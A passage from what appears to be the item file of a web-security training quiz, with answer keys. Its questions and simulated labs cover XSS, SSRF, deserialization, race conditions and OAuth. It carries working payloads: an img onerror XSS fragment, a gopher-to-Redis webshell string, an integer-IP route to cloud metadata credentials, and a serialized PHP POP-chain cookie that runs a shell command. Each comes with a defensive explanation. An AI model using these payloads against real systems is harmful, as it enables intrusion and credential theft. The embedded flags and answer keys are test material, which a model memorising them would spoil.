          "A deterministic token over a guessable input (the username) is not a credential — it is an encoding. Remember-me tokens must be high-entropy random values (128+ bits), stored server-side hashed, rotated on use, and invalidated on logout/password change. The one-wayness of md5 is irrelevant when the attacker computes forward from a known username. This pattern still shows up in legacy code reviews with remarkable regularity.",
      },
    },
    // ---- Q39 SCENARIO DOM XSS source to sink ----
    {
      idx: 39,
      type: "scenario",
      domain: "XSS & Client-Side Chains",
      points: 20,
      prompt: "HANDS-ON — Trace the DOM data flow and craft the fragment payload.",
      scenario: {
        brief:
          "You pulled the JavaScript bundle of a shop's results page and isolated the code that handles the URL fragment. Analyze the source and sink, then produce the exact location.hash value that executes alert(1) the moment the page loads with your fragment.",
        artifacts: [
          {
            name: "results page JS (bundle excerpt)",
            body:
              "// https://shop.meridian.example/results\n" +
              "const q = decodeURIComponent(location.hash.slice(1));\n" +
              "if (q) {\n" +
              "  $('#results-header').html('Results for: <b>' + q + '</b>');\n" +
              "}",
          },
          {
            name: "rendered DOM (after visiting #boots)",
            body:
              "<h2 id=\"results-header\">Results for: <b>boots</b></h2>",
          },
          {
            name: "notes",
            body:
              "- jQuery is loaded (the .html() call is jQuery)\n" +
              "- no CSP header on this origin\n" +
              "- the fragment is never sent to the server",
          },
        ],
        task:
          "Submit the location.hash value (including the leading #) that makes the results header execute alert(1) on page load. Use an <img> element as the delivery vector.",
        format: "The raw fragment string, starting with #<img — e.g. #<img ...>.",
      },
      answer: {
        type: "contains",
        accepted: ["<img", "onerror=alert"],
        explain:
          "The source is location.hash (sliced after the #, then decodeURIComponent — so URL-encoding also works); the sink is jQuery's .html(), which is innerHTML underneath. innerHTML does not execute <script> tags, but it DOES create <img> elements whose failed load fires onerror — so #<img src=x onerror=alert(1)> executes the handler the instant the node is inserted. Classic DOM XSS: nothing ever touches the server, WAFs see nothing, and the fix is rendering untrusted text with .text() (or a sanitizer), never .html().",
      },
    },
    // ---- Q40 gopher SSRF to Redis ----
    {
      idx: 40,
      type: "mcq",
      domain: "SSRF & Request Smuggling",
      points: 10,
      prompt:
        "You found an SSRF in an image importer. Network mapping shows an unauthenticated Redis at 10.10.9.5:6379, and you want to turn the SSRF into command execution. Which URL scheme does the job?",
      options: [
        "gopher://10.10.9.5:6379/_FLUSHALL%0d%0aCONFIG%20SET%20dir%20/var/www%0d%0aCONFIG%20SET%20dbfilename%20shell.php%0d%0aSET%20x%20%3C%3Fphp... — gopher transmits arbitrary raw bytes, so you speak Redis' inline command protocol line by line (the classic gopher SSRF-to-Redis chain ending in a written webshell).",
        "http://10.10.9.5:6379/ — Redis implements a minimal HTTP subset for monitoring.",
        "ftp://10.10.9.5:6379/ — Redis accepts FTP verbs and will store the transferred file.",
        "file:///proc/self/environ — reading local files works over the same port and yields RCE.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Redis' inline protocol is just newline-terminated text, and gopher is a dumb raw pipe — URL-encoded %0d%0a sequences become the line breaks between commands, letting the SSRF write CONFIG SET dir + dbfilename plus a SET containing PHP code, then SAVE a webshell into the webroot. HTTP fetchers speak request/response framing Redis does not understand, and file:// reads one local file but cannot talk to a socket at all. (Defense: Redis auth, protected-mode, bind to loopback, and disabling gopher/dict/file wrappers in your HTTP client.)",
      },
    },
    // ---- Q41 Zip Slip ----
    {
      idx: 41,
      type: "mcq",
      domain: "File Upload & Path Traversal",
      points: 10,
      prompt:
        "A theme import feature extracts uploaded archives:\n\n" +
        "func extract(zr *zip.Reader) {\n" +
        "    for _, f := range zr.File {\n" +
        "        out := filepath.Join(\"/var/www/app/web\", f.Name)   // ← f.Name is attacker-controlled\n" +
        "        os.MkdirAll(filepath.Dir(out), 0755)\n" +
        "        os.Create(out)\n" +
        "    }\n" +
        "}\n\n" +
        "What is the attack?",
      options: [
        "Zip Slip: an archive entry named ../../../var/www/app/web/shell.jsp escapes the extraction directory and writes anywhere the process can — including straight back into the webroot as a server-executable file.",
        "A zip bomb (42.zip style) exhausts memory and yields RCE through the OOM killer.",
        "Symlinks inside the archive execute with root privileges on extraction.",
        "The zip CRC32 acts as a signing oracle for session tokens.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Zip Slip (named by Snyk in 2018) is path traversal via entry names: filepath.Join happily resolves .. segments, so a crafted entry writes outside the target tree. Every archive ecosystem has been bitten — Go, Java's ZipInputStream, Python's zipfile.extractall with members containing ../, and npm packages alike. The fix is rejecting any entry whose cleaned, absolute destination does not start with the intended root. Zip bombs are a DoS, not RCE, and symlinks are a separate (also real) archive hazard.",
      },
    },
    // ---- Q42 SCENARIO integer-notation metadata bypass ----
    {
      idx: 42,
      type: "scenario",
      domain: "SSRF & Request Smuggling",
      points: 20,
      prompt: "HANDS-ON — Pick the URL that slips past the host blocklist and still lands on AWS metadata.",
      scenario: {
        brief:
          "A preview generator fetches URLs you submit, guarded by a hostname blocklist. The deployment runs on EC2, and you want the instance role credentials. Redirects are disabled at the client, so a 302 will not save you.",
        artifacts: [
          {
            name: "fetchguard.py",
            body:
              "BLOCKED_HOSTS = {\"127.0.0.1\", \"localhost\", \"169.254.169.254\", \"0.0.0.0\"}\n\n" +
              "def guarded_fetch(url):\n" +
              "    host = urlparse(url).hostname\n" +
              "    if host in BLOCKED_HOSTS:\n" +
              "        raise Forbidden(host)\n" +
              "    return requests.get(url, allow_redirects=False, timeout=5).text",
          },
          {
            name: "recon note (from your notes app)",
            body:
              "target: AWS EC2 instance role creds\n" +
              "metadata path: /latest/meta-data/iam/security-credentials/\n" +
              "dotted-quad -> 32-bit integer: a.b.c.d == a*16777216 + b*65536 + c*256 + d\n" +
              "(most HTTP stacks happily parse pure-integer hosts)",
          },
        ],
        task:
          "Using the formula in your notes if needed, choose the URL that passes the hostname check AND reaches the instance metadata service.",
        format: "Pick the correct option.",
      },
      options: [
        "http://2852039166/latest/meta-data/iam/security-credentials/ — the 32-bit integer form of 169.254.169.254 (169*16777216 + 254*65536 + 169*256 + 254), which urlparse returns as a hostname string the blocklist never lists.",
        "http://169.254.169.254.example.test/latest/meta-data/ — embedding the IP in a domain name you control resolves to your own server, but your server is not the metadata service.",
        "http://169.254.169.254/latest/meta-data/ — the direct address, which the blocklist rejects verbatim.",
        "http://127.1/latest/meta-data/ — loopback shorthand passes the filter, but it reaches the local host, not the link-local metadata service.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Integer (and hex, octal, and IPv6-mapped) notations of the metadata IP are still routed to 169.254.169.254, but they are DIFFERENT STRINGS for any blocklist that compares hostnames literally: 169*16777216 + 254*65536 + 169*256 + 254 = 2852039166. The same class of bypass includes 0xA9FEA9FE and [::ffff:169.254.169.254]. The only real defense is allowlisting destinations at the network/egress layer (plus IMDSv2) — string blocklists lose the encoding game by construction, and disabled redirects only close the 302 variant.",
      },
    },
    // ---- Q43 SAML signature wrapping ----
    {
      idx: 43,
      type: "mcq",
      domain: "JWT / OAuth / SSO",
      points: 10,
      prompt:
        "During a SAML SSO review you find that the Response XML contains the Assertion's Signature element inside the Assertion itself, and the application picks 'the first Assertion in the document' for session creation. Why is a signature-wrapping (XSW) attack effective here?",
      options: [
        "The verifier locates a Signature and validates the Assertion it wraps — but the application then reads the FIRST Assertion, which the attacker inserted: signature-valid is not the same document as the one used for login, so the attacker's claims (any NameID, any role) become the session.",
        "The X.509 certificate is self-signed, so trust propagates from the attacker's own IdP.",
        "SAML Assertions encrypted with ECB allow block reordering without invalidating the signature.",
        "IdP clock skew makes expired assertions replayable inside the accepted window.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "XSW exploits the gap between what is verified and what is consumed: move the original signed Assertion into an extension/comment position, inject your own unsigned Assertion at the top, and a naive implementation validates one document while logging in from another. Burp's SAML Raider and the original 2008 research document a dozen variants. The fix is verifying that the signed element IS the element used — one reference, one assertion, ID matched — never 'find any signature in the response'.",
      },
    },
    // ---- Q44 refund webhook replay ----
    {
      idx: 44,
      type: "mcq",
      domain: "Business Logic Abuse",
      points: 10,
      prompt:
        "A store's payment webhook handler:\n\n" +
        "app.post('/webhooks/payment', (req, res) => {\n" +
        "  const ev = JSON.parse(req.body);\n" +
        "  if (ev.type === 'charge.refunded') {\n" +
        "    db.credit(ev.data.order, ev.data.amount);\n" +
        "  }\n" +
        "  res.json({ received: true });\n" +
        "});\n\n" +
        "What is the primary abuse?",
      options: [
        "Replay the same refund event N times — there is no signature verification and no event-id idempotency, so the store credits the refund on every receipt (and an attacker who learns the endpoint can forge events outright).",
        "Nothing — payment providers never send the same event twice, making replay impossible.",
        "JSON.parse throws on duplicate keys, which blocks crafted event bodies.",
        "The attack requires the merchant's webhook signing secret, so it is theoretical.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Webhook handlers must assume every delivery is hostile and duplicated: providers retry on failure by design, so replay is not even malicious by accident. Two controls are mandatory — verify the HMAC signature (Stripe's webhook secret, constant-time compare) and enforce idempotency on the event id (unique index, INSERT-or-ignore). Without them, one captured event is a money printer. The provider's retry behavior makes the 'never twice' option exactly backwards.",
      },
    },
    // ---- Q45 PRACTICAL loyalty race condition ----
    {
      idx: 45,
      type: "practical",
      domain: "Business Logic Abuse",
      points: 30,
      prompt: "PRACTICAL LAB — Corroborate the double-redemption race in the loyalty logs, then reproduce it under concurrency to trigger the proof flag.",
      practical: {
        brief:
          "Baltic Mercantile's loyalty service redeems gift cards over an HTTP API on the QA host you are seated at. The reconciliation job has been screaming about duplicate redemptions, and your brief is to prove the race end-to-end: find the evidence in the redemption log, understand the test cards you were issued, then hit the endpoint concurrently with a load generator and capture the sealed proof the API itself emits when a card is redeemed twice in the same window.",
        task:
          "Read the redeem log to confirm the double-spend pattern, check your test card allocation, make one normal redemption to see the baseline response, then reproduce the race with the installed 'hey' load generator (hey -n <total> -c <concurrency> <url>) and capture the flag the API issues on a detected double redemption.",
        format: "rtd{snake_case_words}",
        env: {
          host: "shop-srv",
          user: "qa",
          os: "Ubuntu 22.04 LTS",
          motd: "Baltic Mercantile QA - loyalty service (simulation)",
          files: {
            "/home/qa/README.md":
              "Baltic Mercantile - loyalty race hunt (authorized).\n" +
              "Endpoint: POST http://127.0.0.1:7000/api/redeem  body: {\"code\":\"BM-XXXX\"}\n" +
              "A gift card may be double-spent under concurrency - evidence should be\n" +
              "in /var/log/bm/redeem.log. The load generator 'hey' is installed\n" +
              "(hey -n <total> -c <concurrency> <url>). A sealed proof flag is\n" +
              "issued by the API itself when a double redemption is detected.\n",
            "/home/qa/cards.txt":
              "# test cards issued for this assessment\n" +
              "BM-TEST-42   balance 50.00\n" +
              "BM-TEST-43   balance 10.00\n",
            "/var/log/bm/redeem.log":
              "2025-03-11T09:14:22.481Z redeem ok   card=BM-7Q4K user=881 balance_after=0.00\n" +
              "2025-03-11T09:14:22.481Z redeem ok   card=BM-7Q4K user=881 balance_after=0.00   <-- same millisecond, same card\n" +
              "2025-03-11T09:14:22.510Z alert: duplicate redemption detected by reconciliation job\n",
            "/opt/bm/loyalty-api.conf":
              "# Baltic Mercantile loyalty-api (QA deployment)\n" +
              "PORT=7000\n" +
              "DB=postgresql://bm_qa:REDACTED@127.0.0.1:5432/loyalty\n" +
              "REDEEM_LOCK=off            # TODO: enable SELECT ... FOR UPDATE before prod\n" +
              "IDEMPOTENCY_KEYS=off       # client retries are NOT collapsed\n" +
              "RATE_LIMIT=600/min\n",
            "/home/qa/.bash_history":
              "cat /home/qa/cards.txt\n" +
              "cat /var/log/bm/redeem.log\n" +
              "curl -X POST http://127.0.0.1:7000/api/redeem -d '{\"code\":\"BM-TEST-42\"}'\n" +
              "which hey\n" +
              "hey -n 2 -c 2 http://127.0.0.1:7000/api/redeem\n",
            "/var/log/bm/service.log":
              "2025-03-11T09:14:20.101Z POST /api/redeem 200 12ms\n" +
              "2025-03-11T09:14:20.101Z POST /api/redeem 200 12ms\n" +
              "2025-03-11T09:14:20.510Z reconciler: duplicate redemption flagged (card=BM-7Q4K)\n" +
              "2025-03-11T09:20:00.003Z metrics: reqs=14122 p95=13ms errors=0\n",
          },
          commands: {
            "curl -X POST http://127.0.0.1:7000/api/redeem -d '{\"code\":\"BM-TEST-42\"}'":
              "{\"status\":\"redeem ok\",\"code\":\"BM-TEST-42\",\"balance_after\":25.00}",
            "hey":
              "Summary:\n" +
              "  total=2, concurrent=2\n" +
              "  response 1: {\"status\":\"redeem ok\",\"code\":\"BM-TEST-42\",\"balance_after\":12.50}\n" +
              "  response 2: {\"status\":\"redeem ok\",\"code\":\"BM-TEST-42\",\"balance_after\":12.50}\n" +
              "  ^ both responses saw the same starting balance: the race window was hit\n" +
              "[loyalty-api] sealed proof issued: rtd{race_condition_double_redemption}",
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{race_condition_double_redemption}"],
        explain:
          "The log is the smoking gun: two successful redemptions of BM-7Q4K in the SAME millisecond, both seeing the pre-decrement balance — a classic read-modify-write race with no row lock and no balance constraint. Reproduction is two concurrent requests (hey -n 2 -c 2), and the API's own reconciliation output hands you the sealed proof. Remediation is the standard trio: SELECT ... FOR UPDATE or an atomic UPDATE with a balance guard, a UNIQUE constraint per card redemption, and idempotency keys so retries collapse. Rate limiting would NOT fix it — the race is two requests, not two thousand.",
      },
    },
    // ---- Q46 JEP 290 filters ----
    {
      idx: 46,
      type: "mcq",
      domain: "Deserialization",
      points: 10,
      prompt:
        "A Java service still accepts Java-serialized blobs on a legacy endpoint. Why is an ObjectInputFilter (JEP 290) the recommended defense, while an application-level blacklist of dangerous classes is not?",
      options: [
        "ObjectInputFilter rejects classes, depth and reference counts DURING deserialization, before any object is constructed — while an application blacklist can only inspect data after readObject() has already materialized (and executed) the gadget graph.",
        "It transparently encrypts the serialization stream with a per-JVM key.",
        "It converts Java serialization to JSON on the fly without code changes.",
        "It merely logs the classes it observes for later forensic analysis.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "The damage in gadget-chain attacks happens inside readObject() itself — destructors and readObject callbacks of library classes run while the stream is being parsed. JEP 290's filters hook the stream parser (checkInput before each class is materialized), so a whitelist like 'com.acme.*;!*' stops execution before construction. Blacklists also lose the arms race: CommonsCollections, Spring, Groovy, Jython, Hibernate — the catalogue is far too large to enumerate. Allowlist at the stream level, or better, stop accepting native serialization.",
      },
    },
    // ---- Q47 race mitigations (multi) ----
    {
      idx: 47,
      type: "multi",
      domain: "Business Logic Abuse",
      points: 10,
      prompt:
        "Engineering is fixing a gift-card redemption race. Which changes actually make the double-spend physically impossible? (Choose THREE.)",
      options: [
        "Disabling the submit button in JavaScript after the first click.",
        "Idempotency keys on every money-moving request, so replays and double-submits collapse into one effect server-side.",
        "Database-level uniqueness: one redemption row per card id, enforced by a UNIQUE constraint rather than application checks.",
        "Running the checkout on a single Node.js process so all requests serialize.",
        "Pessimistic row locks (SELECT ... FOR UPDATE) or atomic compare-and-swap updates spanning the entire read-modify-write window.",
      ],
      answer: {
        type: "multi",
        idxs: [1, 2, 4],
        explain:
          "Idempotency keys make retries harmless, a UNIQUE constraint makes the second insert physically fail no matter what the application does, and row locks/atomic updates close the read-modify-write window itself — three layers that survive bugs and traffic spikes. The JavaScript disable is trivially bypassed (it runs on the attacker's side), and a single Node process serializes JS execution but NOT the async database round-trips where the race actually lives. Concurrency bugs are fixed in the data layer, never in the client.",
      },
    },
    // ---- Q48 postMessage origin check ----
    {
      idx: 48,
      type: "mcq",
      domain: "XSS & Client-Side Chains",
      points: 10,
      prompt:
        "A dashboard widget listens for messages:\n\n" +
        "window.addEventListener('message', (e) => {\n" +
        "  document.getElementById('preview').innerHTML = e.data;   // ← no origin check\n" +
        "});\n\n" +
        "What is the impact?",
      options: [
        "Cross-origin DOM XSS: any window holding a reference (opener, embedded iframe, window.open target) can postMessage cross-origin, and with no e.origin check, attacker markup lands straight in innerHTML.",
        "Nothing — postMessage is same-origin only, so no attacker page can reach the listener.",
        "e.data is always a structured clone, and structured clones cannot contain markup.",
        "innerHTML automatically strips event handlers, neutralizing any payload.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "postMessage is cross-origin BY DESIGN — the security contract is that the receiver verifies event.origin (and ideally event.source) against an allowlist before trusting event.data. Rendering that data into innerHTML turns any opener/embedder relationship into stored-XSS-grade execution. The fix is a two-line guard: if (e.origin !== 'https://app.example') return; — plus rendering via textContent or a sanitizer. Structured clones carry arbitrary strings, and innerHTML happily executes event-handler attributes.",
      },
    },
    // ---- Q49 SCENARIO redirect_uri regex bypass ----
    {
      idx: 49,
      type: "scenario",
      domain: "JWT / OAuth / SSO",
      points: 20,
      prompt: "HANDS-ON — Choose the attacker-controlled redirect_uri that slips past the client validation regex.",
      scenario: {
        brief:
          "An OAuth client validates callback URIs for the authorization request with a regular expression. You control a domain (attacker.test) and need the authorization code delivered to YOUR server while the AS believes the redirect stays inside the customer's namespace.",
        artifacts: [
          {
            name: "validate.py (authorization server)",
            body:
              "import re\n\n" +
              "TRUSTED = re.compile(r\"^https://[a-z0-9.-]+\\.nordwind\\.example\")\n\n" +
              "def redirect_allowed(uri: str) -> bool:\n" +
              "    return TRUSTED.match(uri) is not None",
          },
          {
            name: "authorize request (observed)",
            body:
              "GET /authorize?client_id=ledger-web&response_type=code\n" +
              "    &redirect_uri=https%3A%2F%2Fapp.nordwind.example%2Foauth%2Fcb\n" +
              "    &state=xyz\n" +
              "→ redirect_uri forwarded verbatim to redirect_allowed() before the code is issued",
          },
        ],
        task:
          "Pick the attacker-controlled redirect_uri that passes this validation and receives the authorization code.",
        format: "Pick the correct option.",
      },
      options: [
        "https://app.nordwind.example.attacker.test/oauth/cb — the regex is anchored only at the start; [a-z0-9.-]+ eats 'app', the literal '.nordwind.example' matches, and everything after (.attacker.test) is unconstrained: the classic unanchored-suffix capture of an authorization code.",
        "https://nordwind.example.attacker.test/oauth/cb — the missing leading subdomain means [a-z0-9.-]+ still matches the literal .nordwind.example segment later in the string.",
        "http://app.nordwind.example/cb — the scheme downgrade is permitted because the regex only inspects the host portion.",
        "https://app.nordwind.example/cb — the legitimate client URI, re-registered by the attacker through the client dashboard.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "re.match anchors the start but not the end, so any URI that BEGINS like a trusted callback passes — app.nordwind.example.attacker.test is a completely different domain whose prefix happens to match. The code is delivered to the attacker's TLS server and exchanged for tokens. Option two fails because the regex needs the literal '.nordwind.example' AFTER the character class, and 'nordwind.example.attacker.test' never contains that pattern mid-string; http fails the scheme; and option four is the legitimate URI, not attacker-controlled. Fix: exact-match allowlists of full redirect URIs, never regexes.",
      },
    },
    // ---- Q50 token theft via XSS ----
    {
      idx: 50,
      type: "mcq",
      domain: "JWT / OAuth / SSO",
      points: 10,
      prompt:
        "An SPA keeps its access JWT in localStorage. You find a reflected XSS on the marketing page (same origin as the app). What is the realistic impact?",
      options: [
        "Full account takeover: the injected script runs same-origin, reads localStorage.getItem('jwt') and ships the bearer token out — it replays from anywhere until it expires; an HttpOnly cookie would have kept the token out of JavaScript's reach entirely.",
        "Nothing — localStorage is isolated per origin, so no other page can read it (the XSS being same-origin is irrelevant).",
        "The XSS can only deface the page, because the token is signed.",
        "Token theft is harmless because JWTs are bound to the client's TLS session.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "The isolation argument is exactly the trap: the XSS is same-origin, so it enjoys every privilege the page has — including localStorage access. Signing proves who issued the token, not who is presenting it, and JWTs carry no TLS-channel binding by default. HttpOnly cookies trade XSS-theft resistance for CSRF surface (mitigated with SameSite and anti-CSRF tokens); short token TTLs and sender-constrained tokens (DPoP/mTLS) are the modern middle ground.",
      },
    },
    // ---- Q51 Struts OGNL ----
    {
      idx: 51,
      type: "mcq",
      domain: "CMS & Framework Exploitation",
      points: 10,
      prompt:
        "You are writing up CVE-2017-5638 (Apache Struts 2, the Equifax breach vector). What is the actual entry point and mechanism?",
      options: [
        "The Jakarta multipart parser builds an error message from the Content-Type header when an upload is malformed — and that error string is evaluated as OGNL, so %{...} expressions in Content-Type give pre-auth RCE.",
        "OGNL injection through the STRUTS_TOKEN cookie during CSRF validation.",
        "An XXE in the result templates that resolves to remote DTD fetching and file disclosure.",
        "Java deserialization of the session map in the embedded Tomcat session store.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "A single unusual header — Content-Type with a malformed multipart boundary — triggers an exception whose message embeds your header value, and Struts 2's error handling evaluates that message as an OGNL expression. Because OGNL can instantiate classes and call methods, %{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)...} style payloads reach Runtime.exec. It was unauthenticated, internet-facing, and trivially weaponizable — the exact combination that turned it into a mass-compromise event. Patch discipline and WAF rules for OGNL metacharacters both followed.",
      },
    },
    // ---- Q52 PostgreSQL error-based ----
    {
      idx: 52,
      type: "mcq",
      domain: "Injection Mastery",
      points: 10,
      prompt:
        "Injection confirmed in a PostgreSQL filter, and the app displays raw driver errors. Which construct turns query results into the error message itself?",
      options: [
        "CAST((SELECT passwd FROM users LIMIT 1) AS int) — Postgres raises: invalid input syntax for type integer: '<value>' — the data rides out inside the error text.",
        "EXTRACTVALUE(1, CONCAT(0x7e, (SELECT version()))) — the canonical error-based leak for this DBMS.",
        "SLEEP(5) — errors carry no data, but delays are guaranteed on every DBMS.",
        "LOAD_FILE('/etc/passwd') — Postgres reads server files into the error body.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "PostgreSQL's strict typing is the leak: casting a string column to int aborts with the offending value embedded in the error. One row per request, one column — scriptable exfiltration identical in spirit to MySQL's EXTRACTVALUE (which is MySQL-only) or MSSQL's conversion errors. SLEEP is time-based, not error-based, and LOAD_FILE is a MySQL FILE-privilege function. When you see verbose SQL errors, always test a forced type error before reaching for slower blind techniques.",
      },
    },
    // ---- Q53 constant-time token compare ----
    {
      idx: 53,
      type: "mcq",
      domain: "Authentication & Session Attacks",
      points: 10,
      prompt:
        "A password-reset handler compares the user-supplied token against the stored hash like this:\n\n" +
        "if ($_GET['t'] === $row['reset_hash']) { allowReset(); }   // string === string\n\n" +
        "Which replacement removes the timing side channel from the comparison itself?",
      options: [
        "hash_equals($row['reset_hash'], $_GET['t']) — a constant-time comparison built exactly for verifying secrets.",
        "strcmp($row['reset_hash'], $_GET['t']) === 0 — the C library call is already constant-time.",
        "substr($_GET['t'], 0, 8) === substr($row['reset_hash'], 0, 8) — comparing fewer characters reduces the leak surface.",
        "md5($_GET['t']) === $row['reset_hash'] — hashing the input first makes the comparison unpredictable.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "=== and strcmp short-circuit on the first mismatching byte, leaking prefix information through response timing; hash_equals compares in time independent of where the strings differ — that is its entire reason to exist (PHP 5.6+; equivalents: crypto.timingSafeEqual in Node, hmac.compare_digest in Python). Truncating both sides weakens the token, and md5-ing the input changes nothing about the comparison that follows. Remote timing attacks are noisy but demonstrated; the fix costs one function call, so there is no argument.",
      },
    },
    // ---- Q54 h2.CL smuggling ----
    {
      idx: 54,
      type: "mcq",
      domain: "SSRF & Request Smuggling",
      points: 10,
      prompt:
        "An edge proxy speaks HTTP/2 to clients and HTTP/1.1 to the origin. Per Kettle's HTTP/2 smuggling research, what is an h2.CL desync?",
      options: [
        "An HTTP/2 request declares a content-length that disagrees with the DATA frames actually sent — when the translating proxy writes the HTTP/1.1 request with the declared length, surplus stream bytes become the start of the next request on the backend connection.",
        "Sending both Content-Length and Transfer-Encoding inside a single HTTP/2 request, which the RFC permits but proxies mishandle.",
        "Smuggling a second request through the :path pseudo-header with an embedded CRLF.",
        "Upgrading the connection to WebSocket without completing the upgrade handshake, leaving the socket half-open.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "HTTP/2 carries length in framing, so a content-length header is redundant metadata — but a downgrade proxy may trust it when writing HTTP/1.1. Declare 6 bytes, send 20, and the leftover 14 prefix the next victim request: same poisoning primitive as classic CL.TE, new transport. The companion variant h2.TE abuses smuggled transfer-encoding headers. Defenses: proxies must recompute framing on translation and never honor body-length headers from h2, and origins should reject requests whose framing disagrees.",
      },
    },
    // ---- Q55 PRACTICAL PHP POP chain in vendor lib ----
    {
      idx: 55,
      type: "practical",
      domain: "Deserialization",
      points: 30,
      prompt: "PRACTICAL LAB — Discover the POP gadget in the vendor cache library and deliver it through the remember-me cookie.",
      practical: {
        brief:
          "Fjord Analytics runs a dashboard app whose remember-me cookie is PHP-serialized and unserialized without restrictions. You have shell access to the app host with the full source tree, including the vendor libraries. Somewhere in the Quantum\Cache package is a destructor-driven gadget; a QA payload helper also lives on the box.",
        task:
          "Audit the vendor classes under /var/www/fjord/vendor/quantum/cache to find the gadget chain, run the payload helper to mint the serialized object, then deliver it as the remember cookie via curl to trigger the chain and read the flag the webshell command emits.",
        format: "rtd{snake_case_words}",
        env: {
          host: "legacy-app",
          user: "dev",
          os: "Ubuntu 20.04 LTS",
          motd: "Fjord Analytics app host - authorized assessment (simulation)",
          files: {
            "/home/dev/notes.md":
              "Fjord Analytics - deserialization assessment.\n" +
              "App: http://127.0.0.1:8500. The \"remember me\" cookie is PHP-serialized\n" +
              "and the app calls unserialize() without allowed_classes.\n" +
              "Vendor lib: /var/www/fjord/vendor/quantum/cache - audit both classes\n" +
              "for a usable POP chain, then use the helper:\n" +
              "    php /home/dev/make_payload.php <command>\n" +
              "Deliver the payload as the remember cookie with curl.\n",
            "/var/www/fjord/index.php":
              "<?php\n" +
              "require '/var/www/fjord/vendor/quantum/cache/Cache.php';\n" +
              "require '/var/www/fjord/vendor/quantum/cache/SysBackend.php';\n" +
              "\n" +
              "if (isset($_COOKIE['remember'])) {\n" +
              "    $obj = unserialize($_COOKIE['remember']);   // no allowed_classes\n" +
              "    setcookie('remember', '', time()-3600);\n" +
              "}\n" +
              "echo \"Fjord Analytics dashboard\";\n",
            "/var/www/fjord/composer.json":
              "{\n" +
              "  \"require\": {\n" +
              "    \"php\": \">=7.4\",\n" +
              "    \"quantum/cache\": \"1.3.0\"\n" +
              "  }\n" +
              "}\n",
            "/var/www/fjord/vendor/quantum/cache/Cache.php":
              "<?php\n" +
              "namespace Quantum\\Cache;\n" +
              "\n" +
              "class Store {\n" +
              "    public $backend;   // any object exposing flush($key)\n" +
              "    public $key;\n" +
              "\n" +
              "    public function __destruct() {\n" +
              "        $this->backend->flush($this->key);\n" +
              "    }\n" +
              "}\n",
            "/var/www/fjord/vendor/quantum/cache/SysBackend.php":
              "<?php\n" +
              "namespace Quantum\\Cache;\n" +
              "\n" +
              "class SysBackend {\n" +
              "    public function flush($key) {\n" +
              "        // $key is interpolated into a shell command in debug builds\n" +
              "        system(\"logger cache-flush \" . $key);\n" +
              "    }\n" +
              "}\n",
            "/home/dev/make_payload.php":
              "<?php\n" +
              "// usage: php make_payload.php <command>\n" +
              "require '/var/www/fjord/vendor/quantum/cache/Cache.php';\n" +
              "require '/var/www/fjord/vendor/quantum/cache/SysBackend.php';\n" +
              "\n" +
              "use Quantum\\Cache\\Store;\n" +
              "use Quantum\\Cache\\SysBackend;\n" +
              "\n" +
              "$cmd = $argv[1] ?? 'id';\n" +
              "$p = new Store();\n" +
              "$p->backend = new SysBackend();\n" +
              "$p->key = \"; \" . $cmd;\n" +
              "echo urlencode(serialize($p)) . \"\\n\";\n",
          },
          commands: {
            "php /home/dev/make_payload.php":
              "[*] chain: Quantum\\Cache\\Store::__destruct -> backend->flush(key) -> SysBackend::flush -> system(\"logger cache-flush \".key)\n" +
              "[*] key = \"; cat /flag.txt\"\n" +
              "[+] ready-to-run delivery:\n" +
              "curl http://127.0.0.1:8500/ -H \"Cookie: remember=O%3A19%3A%22Quantum%5CCache%5CStore%22%3A2%3A%7Bs%3A7%3A%22backend%22%3BO%3A24%3A%22Quantum%5CCache%5CSysBackend%22%3A0%3A%7B%7Ds%3A3%3A%22key%22%3Bs%3A15%3A%22%3B%20cat%20%2Fflag.txt%22%3B%7D\"",
            "curl http://127.0.0.1:8500/": "Fjord Analytics dashboard",
            "curl http://127.0.0.1:8500/ -H \"Cookie: remember=O%3A19%3A%22Quantum%5CCache%5CStore%22%3A2%3A%7Bs%3A7%3A%22backend%22%3BO%3A24%3A%22Quantum%5CCache%5CSysBackend%22%3A0%3A%7B%7Ds%3A3%3A%22key%22%3Bs%3A15%3A%22%3B%20cat%20%2Fflag.txt%22%3B%7D\"":
              "[cache] Store::__destruct() invoked\n" +
              "[logger] cache-flush ; cat /flag.txt\n" +
              "rtd{pop_chain_gadget_in_vendor_lib}",
            "curl http://127.0.0.1:8500/ -H 'Cookie: remember=O%3A19%3A%22Quantum%5CCache%5CStore%22%3A2%3A%7Bs%3A7%3A%22backend%22%3BO%3A24%3A%22Quantum%5CCache%5CSysBackend%22%3A0%3A%7B%7Ds%3A3%3A%22key%22%3Bs%3A15%3A%22%3B%20cat%20%2Fflag.txt%22%3B%7D'":
              "[cache] Store::__destruct() invoked\n" +
              "[logger] cache-flush ; cat /flag.txt\n" +
              "rtd{pop_chain_gadget_in_vendor_lib}",
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{pop_chain_gadget_in_vendor_lib}"],
        explain:
          "The gadget is two classes deep in the vendor tree: Store::__destruct() calls $this->backend->flush($this->key), and SysBackend::flush() interpolates $key into system() — so a Store whose backend is a SysBackend and whose key is '; cat /flag.txt' executes your command the moment the destructor runs at the end of unserialize(). The helper serializes and URL-encodes the graph, and delivering it as the remember cookie triggers the chain server-side. unserialize() without allowed_classes on user input is critical by definition; the fix is signed, inert cookies (or moving to server-side sessions) — the vendor library can never be audited 'safe' against POP chains.",
      },
    },
    // ---- Q56 .NET ViewState ----
    {
      idx: 56,
      type: "mcq",
      domain: "Deserialization",
      points: 10,
      prompt:
